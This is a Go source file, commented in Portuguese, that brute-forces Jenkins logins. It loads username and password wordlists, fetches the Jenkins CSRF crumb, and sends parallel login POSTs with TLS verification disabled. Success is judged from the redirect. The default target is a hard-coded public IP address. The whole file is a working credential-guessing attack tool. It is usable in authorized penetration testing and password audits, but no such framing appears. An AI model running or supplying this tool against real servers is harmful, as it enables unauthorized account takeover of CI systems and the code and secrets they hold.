package main

import (
	"bufio"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io/ioutil"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"
)

const numWorkers = 10 // numero de goroutines concorrentes

// crumbInfo guarda as informacoes do crumb do Jenkins.
type crumbInfo struct {
	Field string
	Value string
}

// attempt representa uma tentativa de login.
type attempt struct {
	user  string
	pass  string
	index int
}

// parseLocationPath extrai o path (ex: "/loginError", "/") de uma URL de Location.
func parseLocationPath(location string) string {
	if location == "" {
		return "/"
	}
	if strings.HasPrefix(location, "https://") || strings.HasPrefix(location, "http://") {
		u, err := url.Parse(location)
		if err == nil {
			return u.Path
		}
		parts := strings.SplitN(location, "/", 4)
		if len(parts) >= 4 {
			return "/" + strings.Join(parts[3:], "/")
		}
	}
	return location
}

// loadLines le um arquivo de texto, retornando as linhas nao vazias.
// Linhas comecando com # sao ignoradas.
func loadLines(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	var lines []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			lines = append(lines, line)
		}
	}
	return lines, scanner.Err()
}

// hasProtocol verifica se a URL ja tem http:// ou https://.
func hasProtocol(u string) bool {
	_, err := url.ParseRequestURI(u)
	if err != nil {
		return false
	}
	return strings.HasPrefix(u, "http://") || strings.HasPrefix(u, "https://")
}

// fetchCrumbFromAPI tenta obter o crumb via /crumbIssuer/api/json.
func fetchCrumbFromAPI(client *http.Client, jenkinsURL string) *crumbInfo {
	resp, err := client.Get(jenkinsURL + "/crumbIssuer/api/json")
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil
	}

	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		return nil
	}

	var data struct {
		Crumb             string `json:"crumb"`
		CrumbRequestField string `json:"crumbRequestField"`
	}
	if err := json.Unmarshal(body, &data); err != nil {
		return nil
	}
	if data.Crumb == "" {
		return nil
	}

	field := data.CrumbRequestField
	if field == "" {
		field = "Jenkins-Crumb"
	}
	return &crumbInfo{Field: field, Value: data.Crumb}
}

// fetchCrumbFromHTML procura o crumb no HTML da pagina de login.
// Verifica hidden inputs, meta tags e atributos data-* que contenham "crumb".
func fetchCrumbFromHTML(client *http.Client, jenkinsURL string) *crumbInfo {
	resp, err := client.Get(jenkinsURL + "/login")
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil
	}

	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		return nil
	}
	html := string(body)

	patterns := []struct {
		field string
		re    *regexp.Regexp
	}{
		{"Jenkins-Crumb", regexp.MustCompile(`(?i)name=["']Jenkins-Crumb["'][^>]*value=["']([^"']+)["']`)},
		{"Jenkins-Crumb", regexp.MustCompile(`(?i)value=["']([^"']+)["'][^>]*name=["']Jenkins-Crumb["']`)},
		{"Jenkins-Crumb", regexp.MustCompile(`(?i)<meta[^>]*name=["']Jenkins-Crumb["'][^>]*content=["']([^"']+)["']`)},
		{"crumb", regexp.MustCompile(`(?i)name=["']crumb["'][^>]*value=["']([^"']+)["']`)},
		{"crumb", regexp.MustCompile(`(?i)data-crumb=["']([^"']+)["']`)},
	}

	for _, p := range patterns {
		matches := p.re.FindStringSubmatch(html)
		if len(matches) >= 2 && matches[1] != "" {
			return &crumbInfo{Field: p.field, Value: matches[1]}
		}
	}

	return nil
}

// fetchCrumb tenta obter o crumb primeiro via API e, se nao encontrar, via HTML.
func fetchCrumb(client *http.Client, jenkinsURL string) *crumbInfo {
	if crumb := fetchCrumbFromAPI(client, jenkinsURL); crumb != nil {
		return crumb
	}
	return fetchCrumbFromHTML(client, jenkinsURL)
}

// BruteForce tenta fazer login no Jenkins com todas as combinacoes de usuario/senha.
// Usa pool de goroutines para tentativas paralelas.
// Detecta automaticamente a presenca de Jenkins crumb (API e HTML) e o utiliza quando disponivel.
// Retorna true se encontrar pelo menos uma combinacao valida.
func BruteForce(jenkinsURL string, users []string, passwords []string) bool {
	jar, _ := cookiejar.New(nil)

	client := &http.Client{
		Jar:     jar,
		Timeout: 10 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, //nolint:gosec
		},
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	// Detectar crumb antes de iniciar as tentativas (API + HTML).
	crumb := fetchCrumb(client, jenkinsURL)
	if crumb != nil {
		fmt.Printf("🍪 Crumb detectado (%s: %s) - sera usado nos POSTs\n", crumb.Field, crumb.Value)
	} else {
		fmt.Println("ℹ️  Nenhum crumb disponivel (API e HTML) - prosseguindo sem crumb")
	}

	total := len(users) * len(passwords)

	// Montar fila de tentativas.
	attempts := make(chan attempt, total)
	i := 0
	for _, user := range users {
		for _, pass := range passwords {
			i++
			attempts <- attempt{user: user, pass: pass, index: i}
		}
	}
	close(attempts)

	var wg sync.WaitGroup
	var mu sync.Mutex
	found := false

	fmt.Printf("🚀 Iniciando %d tentativas com %d workers...\n", total, numWorkers)

	for w := 0; w < numWorkers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for a := range attempts {
				data := url.Values{}
				data.Set("j_username", a.user)
				data.Set("j_password", a.pass)
				data.Set("from", "/")
				data.Set("Submit", "Sign in")

				targetURL := jenkinsURL + "/j_spring_security_check"
				req, err := http.NewRequest("POST", targetURL, strings.NewReader(data.Encode()))
				if err != nil {
					mu.Lock()
					fmt.Printf("  [%d/%d] ❌ Erro ao criar request: %s | %s:%s\n", a.index, total, err, a.user, a.pass)
					mu.Unlock()
					continue
				}
				req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
				if crumb != nil {
					req.Header.Set(crumb.Field, crumb.Value)
				}

				resp, err := client.Do(req)
				if err != nil {
					mu.Lock()
					fmt.Printf("  [%d/%d] ❌ Erro: %s | %s:%s\n", a.index, total, err, a.user, a.pass)
					mu.Unlock()
					continue
				}

				_, _ = ioutil.ReadAll(resp.Body)
				resp.Body.Close()

				location := resp.Header.Get("Location")
				locationPath := parseLocationPath(location)

				isSuccess := (resp.StatusCode == http.StatusOK) ||
					(resp.StatusCode == http.StatusFound && locationPath != "/loginError")

				mu.Lock()
				if isSuccess {
					fmt.Printf("  [%d/%d] ✅ SUCESSO | %s:%s (HTTP %d, Location: %s)\n",
						a.index, total, a.user, a.pass, resp.StatusCode, location)
					found = true
				} else {
					fmt.Printf("  [%d/%d] ❌ FALHA  | %s:%s (HTTP %d, Location: %s)\n",
						a.index, total, a.user, a.pass, resp.StatusCode, location)
				}
				mu.Unlock()

				time.Sleep(200 * time.Millisecond)
			}
		}()
	}

	wg.Wait()
	return found
}

func main() {
	// Arquivos com usuarios e senhas (um por linha)
	userFile := "user_jenkins.txt"
	passFile := "pass_jenkins.txt"
	if len(os.Args) > 2 {
		userFile = os.Args[2]
	}
	if len(os.Args) > 3 {
		passFile = os.Args[3]
	}

	// Pegar IP/URL do Jenkins pelo argumento ou usar o padrao
	jenkinsURL := "https://34.173.178.200:8443"
	if len(os.Args) > 1 {
		jenkinsURL = os.Args[1]
	}

	if !hasProtocol(jenkinsURL) {
		jenkinsURL = "https://" + jenkinsURL
	}

	// Carregar usuarios e senhas dos arquivos
	users, err := loadLines(userFile)
	if err != nil {
		fmt.Printf("❌ Erro ao ler %s: %v\n", userFile, err)
		os.Exit(1)
	}
	passwords, err := loadLines(passFile)
	if err != nil {
		fmt.Printf("❌ Erro ao ler %s: %v\n", passFile, err)
		os.Exit(1)
	}

	fmt.Printf("🎯 Jenkins URL: %s\n", jenkinsURL)
	fmt.Printf("👥 Usuarios (%s): %d\n", userFile, len(users))
	fmt.Printf("🔑 Senhas (%s): %d\n", passFile, len(passwords))
	fmt.Printf("📊 Total de combinacoes: %d\n", len(users)*len(passwords))
	fmt.Println(strings.Repeat("-", 50))

	// Executar brute force
	found := BruteForce(jenkinsURL, users, passwords)

	if found {
		fmt.Println("\n✅ Credenciais encontradas!")
	} else {
		fmt.Println("\n❌ Nenhuma credencial encontrada.")
	}
}
